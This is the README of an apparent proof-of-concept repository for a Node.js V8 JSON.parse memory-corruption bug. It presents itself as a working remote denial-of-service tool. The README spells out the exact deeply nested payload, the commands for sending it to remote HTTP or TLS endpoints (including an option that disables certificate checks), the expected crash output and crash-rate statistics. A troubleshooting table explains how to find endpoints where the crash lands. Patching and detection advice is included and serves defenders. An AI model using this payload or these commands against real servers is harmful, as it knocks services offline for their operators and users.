# 🧨 ParseFall

A proof-of-concept for **CVE-2026-143945** — the Node.js V8 JSON parser bug
that shipped between **26.0.0** and **26.15.0** and was fixed in **26.15.1**.

The interesting part isn't that a malformed JSON document crashes Node. It's
*when* it crashes: **inside `JSON.parse()`, before the `SyntaxError` ever
reaches your `catch` block** 💥. The damage is already done by the time your
error handler runs.

⚠️ **For authorised testing and research only.** Use only against systems you
own or have explicit written permission to test.

---

## 📂 What's here

| Path | What it does |
| :--- | :--- |
| 🧪 `poc/local_poc.js` | Runs the payload locally, demonstrates the type confusion |
| 🖥️ `poc/http-target.js` | Minimal vulnerable HTTP server that JSON-parses request bodies |
| 🚀 `poc/remote_poc.py` | Sends the malformed payload over HTTP to trigger the DoS (requires body reuse after failed parse) |
| 📖 `doc/technical-analysis.md` | Root-cause analysis, value-type map, and full test results |

⚠️ Node.js `26.15.0` and `26.15.1` tarballs are not committed (see `.gitignore`);
grab them from `nodejs.org/dist/` if you want to reproduce locally.

---

## 📋 Prerequisites

- **Node.js 26.0.0 – 26.15.0** (vulnerable) — or **26.15.1+** (fixed) for comparison
- **Python 3** (standard library only — no `pip install` needed)

**Step 1 — Download a vulnerable Node build 📦**

    curl -O https://nodejs.org/dist/v26.15.0/node-v26.15.0-linux-x64.tar.xz
    tar xf node-v26.15.0-linux-x64.tar.xz

Optional — grab the fixed build to compare:

    curl -O https://nodejs.org/dist/v26.15.1/node-v26.15.1-linux-x64.tar.xz
    tar xf node-v26.15.1-linux-x64.tar.xz

---

## ⚡ Quick Start — How to use the PoC

### 1. Local Demonstration (Type Confusion) 🧪

    ./node-v26.15.0-linux-x64/bin/node poc/local_poc.js

Custom depth (default `10000`, threshold `~7200`):

    ./node-v26.15.0-linux-x64/bin/node poc/local_poc.js 12000

**Expected output on vulnerable `26.15.0` 🔴:**

    [*] Node v26.15.0 | V8 14.6
    [*] Payload depth: 10000 (threshold: ~7200)
    [1] JSON.parse threw: SyntaxError — caught (this is NOT the bug)
    [2] split('\n') on reused string:
        typeof   = string
        isArray  = false
        length   = 3

    [!] VULNERABLE: String.prototype.split() returned a non-Array value.
        The V8 heap is corrupted. This is the type confusion.

**Expected output on fixed `26.15.1` 🟢:**

    [+] split() returned a proper Array — build appears FIXED.

The `length = 3` is the giveaway 🕵️ — the corrupted value reads the first 3
bytes of the payload (`[1,`) and treats that as the string length.

---

### 2. Remote DoS Trigger 🚀

**Trigger condition:** parsing the JSON body alone does **not** guarantee a
crash. The target application must **reuse the request body after the failed
`JSON.parse()`** — for example calling `body.split("\n")`, logging/echoing the
body, or otherwise processing the same string. An endpoint that parses JSON
and immediately returns `400` without touching the body again may stay up even
on a vulnerable build.

**Terminal A** — start the intentionally vulnerable target:

    ./node-v26.15.0-linux-x64/bin/node poc/http-target.js

Expected:

    [target] listening on 127.0.0.1:18080 — node v26.15.0
    [target] NOTE: this server is only vulnerable on Node 26.0.0 .. 26.15.0

**Terminal B** — send the exploit payload:

    python3 poc/remote_poc.py 127.0.0.1 18080

**Expected output on vulnerable target that reuses the body 🔴:**

    [*] target  http://127.0.0.1:18080/
    [*] payload 40002 bytes, depth 10000
    [*] request completed in 0.02s
    [!] target connection FAILED: connection closed with no response
        -> consistent with a crash (DoS). Verify the process is gone / restarts.

In **Terminal A**, the server dies with a V8 fatal error:

    FATAL ERROR: Context::GetNumberOfEmbedderDataFields Not a native context
    ...
    segmentation fault  ./node-v26.15.0-linux-x64/bin/node poc/http-target.js

**What a normal HTTP response means 🟢/🟡:**

| Observed response | Possible cause |
| :--- | :--- |
| `400 Bad Request`, server stays up | Patched build (26.15.1+), **or** vulnerable build whose endpoint does not reuse the body after the failed parse, or a proxy absorbed the request |
| `200` / `401` / `404`, server stays up | Endpoint likely did not parse JSON, did not reuse the body, or patched build |
| Connection closed / reset | Consistent with crash (DoS) if the endpoint reuses the body |
| Timeout | Event-loop wedge (also a DoS) or slow target |

A `400` response alone does **not** prove the target is patched.

---

### 3. Safe Dry-Run 🔍

    python3 poc/remote_poc.py 127.0.0.1 18080 --dry-run

Output:

    [*] target  http://127.0.0.1:18080/
    [*] payload 40002 bytes, depth 10000
    [*] dry-run: nothing sent

---

### 4. Testing a Remote / HTTPS Endpoint 🌐

    python3 poc/remote_poc.py example.internal 443 --tls --path /api/json --depth 15000 --timeout 15

TLS certificate and hostname verification are **enabled by default**. For
authorised test targets with self-signed certificates only:

    python3 poc/remote_poc.py example.internal 443 --tls --insecure --path /api/json

---

## 🧪 What We Observed During Testing

All tests below were run locally against official Node.js Linux x64 binaries.
No live third-party service was targeted.

### Value-type map (which payloads corrupt memory)

| Prefix | Value type | Observed result on `26.15.0` |
| :--- | :--- | :--- |
| `[0,` `[1,` `[-1,` `[0.1,` `[1.5e2,` `[9999,` `[1234,` | Number | **Crash** (SIGSEGV / `FATAL ERROR`) or hang |
| `[123,` | Number | **Deterministic type confusion** (20/20 runs: `type=string`, `isArray=false`, `len=5`) |
| `[1.0,` `[1e5,` | Float | Type confusion (`type=string`, `len=5`) |
| `[true,` `["x",` `[null,` | Boolean / String / Null | **No corruption** (`type=object`, `isArray=true`, `len=10001`) |

### Remote outcome distribution (`[1234,` with valid pre-request, 10 runs)

- `CRASH (0-byte response)`: **5 / 10**
- `HANG (connection timeout / event-loop wedge)`: **3 / 10**
- `Response (type=string, len=6, value=\u0000...)`: **2 / 10**

The non-determinism is tied to heap/allocator state at the moment of the corrupting parse.

### Heap spray result

Spraying 100 KB of `"Z"` (`0x5a`) via a valid request before triggering `[1234,`
did **not** leak `Z` bytes into `parts_value`. The response contained six
`\u0000` null bytes, showing the corrupted pointer read zeroed pages
(`mmap`/fresh allocator memory), not attacker-sprayed heap.

### Crash signatures seen

- `FATAL ERROR: Context::GetNumberOfEmbedderDataFields Not a native context` (V8 abort, SIGILL / `IOT instruction`)
- Raw `segmentation fault` (SIGSEGV)
- `trace trap` (SIGTRAP)
- Event-loop hang (curl timeout, process unresponsive)

---

## 🛠️ CLI Reference

### `poc/remote_poc.py`

    python3 remote_poc.py <host> <port> [options]

      --path PATH       HTTP path to POST to          (default: /)
      --depth N         JSON nesting depth            (default: 10000)
      --tls             Use TLS (certificate + hostname verification enabled by default)
      --insecure        Disable TLS verification (authorised self-signed targets only)
      --timeout N       Socket timeout in seconds     (default: 10)
      --dry-run         Print payload shape, send nothing

### `poc/local_poc.js`

    node local_poc.js [depth]      # default: 10000

### `poc/http-target.js`

    node http-target.js [port]     # default: 18080 (127.0.0.1)

---

## 🧬 The Payload

`'[1,\n'` repeated 10,000 times, then `'1]'`:

    [1,
    [1,
    [1,
      ... x 10000 ...
    1]

1. 🔁 **`[1,`** — opens nested arrays, forcing recursive parser descent.
2. 🥷 **`\n`** — newline separator; cosmetic / WAF noise.
3. 💣 **`1]`** — closes only the innermost array; 9,999 remain open → `SyntaxError`.

Threshold is empirically **~7,200** levels. At 10,000, corruption is reliable.

---

## 🎯 Scope — Does and Doesn't

**✅ Does:**
- Triggers the V8 `HandleScope` use-after-free
- Causes remote unauthenticated DoS **when the target reuses the request body after the failed parse**
- Demonstrates local type confusion (`split()` returns `String`)
- Maps value-type dependence (numeric vs non-numeric) and crash modes
- Verifies TLS certificates by default on HTTPS targets

**❌ Doesn't:**
- Guarantee a crash on every JSON-parsing endpoint — parsing alone does not establish the crash; body reuse after the failed parse is required
- Achieve remote code execution (RCE) from a black-box target
- Leak attacker-sprayed heap bytes in the tested spray scenario

**RCE note 🔓:** A working RCE was privately reproduced by the Node.js team. It required an endpoint that echoes parsed JSON, binary-specific offsets/grooming for the exact Node build, and no reverse proxy in front (nginx blocks the demonstrated RCE, though not the crash). That exploit is not public.

---

## 🩺 If You Run Node.js in Production

**Patch to 26.15.1+** 🚑. If you cannot patch immediately:

- 🧱 **Cap JSON depth at the proxy** (100 levels blocks this payload completely)
- 📏 **Cap request body size** (~40 KB at depth 10,000)
- 🚦 **Alert/rate-limit malformed deep JSON**
- ⛔ **Do not rely on `try/catch`** — corruption happens inside V8 before JS handles the exception

### 🚨 Signs you've been hit
- Node process dies with `SIGSEGV` (139) or `SIGILL` (132)
- `FATAL ERROR: Context::GetNumberOfEmbedderDataFields Not a native context`
- Event loop wedges and recovers after supervisor restart
- Request bodies containing thousands of consecutive `[` or `{`

---

## 🔧 Troubleshooting

| Symptom | Cause | Fix |
| :--- | :--- | :--- |
| `TLS verification failed` | Untrusted / self-signed cert | Use a valid cert, or `--insecure` only for authorised test targets |
| `isArray=true` on 26.15.0 | Depth too low | Use `depth 10000` |
| `RESPONDED 400`, server stays up | Patched build **or** endpoint doesn't reuse body after failed parse | Try an endpoint that processes the body (echo/log/split); 400 alone is not proof of patch |
| `RESPONDED 200 OK` | Endpoint didn't parse JSON or didn't reuse body | Try another JSON path; check `node -v` |
| `connect failed` | Server not running | Start `http-target.js` first |
| Target hangs | Event loop wedge | Also valid DoS; restart target |
| Python `SyntaxError` | File newlines lost in paste | Upload file instead of web paste |

---

## 📚 Further Reading

- 📄 Node.js Advisory: https://nodejs.org/en/blog/vulnerability/december-2026-json-parse-vulnerability
- 🆔 CVE Record: https://www.cve.org/CVERecord?id=CVE-2026-143945
- 🔧 V8 Fix Commit: `c00d450dc6098c50b94569ec8ae8a5c0ca77cb7f`
- ⬇️ Fixed Build: https://nodejs.org/dist/v26.15.1/
- - 🧭 **Original inspiration / reference PoC**: https://github.com/badrelhouari/cve-2026-143945

---

## ⚖️ Responsible Use

⚠️ This is a working DoS tool. Unauthorised use against systems you do not own or have written permission to test is illegal (U.S. CFAA, UK Computer Misuse Act, Pakistan PECA 2016, etc.). The authors accept no liability for misuse.
